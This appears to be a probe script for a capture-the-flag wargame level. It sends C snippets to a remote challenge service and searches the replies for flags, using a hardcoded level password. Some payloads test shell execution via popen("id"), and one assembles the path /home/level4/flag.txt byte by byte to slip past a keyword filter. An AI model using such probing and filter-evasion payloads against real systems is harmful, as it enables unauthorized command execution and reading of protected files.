#!/usr/bin/env python3
import re

from probe_chain import FLAG_RE, run_payload

USER = "level4"
PASSWORD = "FLAG-BE79t326XS03122r5A4206tv395P64WB"
PORT = 10257

TESTS = {
    "printf": 'printf("HELLO-L4\\n");',
    "puts": 'puts("HELLO-L4");',
    "varargs": 'long x=123; printf("x=%ld\\n",x);',
    "addrputs": 'printf("puts=%p printf=%p\\n",puts,printf);',
    "malloc": 'char *p=malloc(16); printf("p=%p\\n",p);',
    "fgetcstdin": 'int c=fgetc(stdin); printf("c=%d\\n",c);',
    "popenlit": 'FILE *f=popen("id","r"); printf("f=%p\\n",f);',
    "slashpath": 'printf("/home/level4/");',
    "dot": 'printf("a.b");',
    "wordflag": 'printf("flag");',
    "ptrwrite": 'char *p="ABCDEFG"; printf("%c%c%c\\n",*p,*(p+1),*(p+2));',
    "makepath": 'char *p=malloc(32); char *q=p; *q++=47; *q++=104; *q++=111; *q++=109; *q++=101; *q++=47; *q++=108; *q++=101; *q++=118; *q++=101; *q++=108; *q++=52; *q++=47; *q++=102; *q++=108; *q++=97; *q++=103; *q++=46; *q++=116; *q++=120; *q++=116; *q=0; printf("%s\\n",p);',
}


def main():
    for name, payload in TESTS.items():
        print(f"===== {name} =====")
        out = run_payload(USER, PASSWORD, PORT, payload, wait=1.5)
        print(out)
        flags = FLAG_RE.findall(out)
        if flags:
            print(f"FLAGS={flags}")


if __name__ == "__main__":
    main()
